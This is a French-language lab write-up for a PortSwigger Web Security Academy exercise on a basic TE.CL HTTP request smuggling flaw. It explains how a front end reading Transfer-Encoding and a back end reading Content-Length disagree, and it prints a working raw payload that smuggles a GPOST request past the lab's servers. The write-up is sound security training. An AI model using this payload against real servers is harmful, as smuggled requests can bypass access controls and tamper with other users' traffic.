---
icon: right-left
---

# Vulnérabilité TE.CL – Smuggling HTTP Request

### HTTP request smuggling, basic TE.CL vulnerability

{% embed url="https://portswigger.net/web-security/request-smuggling/lab-basic-te-cl" %}

Dans ce scénario, l’application utilise un serveur frontal et un serveur interne. Le **serveur back-end ne prend pas en charge le chunked encoding**, tandis que le **serveur front-end accepte uniquement les méthodes GET et POST**. Cette différence de comportement permet d’exploiter une vulnérabilité de type **TE.CL**, où le serveur frontal interprète la requête selon l’en-tête _Transfer-Encoding_, tandis que le serveur interne se base sur _Content-Length_.

#### **Objectif du laboratoire**

Injecter une requête dans le flux HTTP de manière à ce que la **requête suivante traitée par le serveur back-end semble utiliser la méthode `GPOST`**, ce qui valide le labo.

#### **Notes importantes**

* Même si le labo supporte HTTP/2, la technique attendue repose exclusivement sur des mécanismes propres à **HTTP/1**. Le protocole doit donc être modifié manuellement dans Burp Repeater si nécessaire.
* Les champs de longueur peuvent être difficiles à manipuler correctement. L’extension **HTTP Request Smuggler** disponible dans le BApp Store facilite cette tâche.

#### **Exemple de charge utile exploitant TE.CL**

Dans cette attaque, le serveur frontal interprète le message en mode _chunked_, tandis que le serveur back-end calcule la fin de la requête via _Content-Length_, permettant d’introduire une seconde requête :

```http
POST / HTTP/1.1
Host: 0acf00f80484e31881442f77004300cd.web-security-academy.net
Connection: keep-alive
Transfer-Encoding: chunked
Content-Type: application/x-www-form-urlencoded
Content-Length: 4

72
GPOST / HTTP/1.1
Host: 0acf00f80484e31881442f77004300cd.web-security-academy.net
Content-Length: 20

test=test
0


```

<figure><img src="../../.gitbook/assets/{932C65B6-9E74-474F-AAE8-2D69B1E75730}.png" alt=""><figcaption></figcaption></figure>
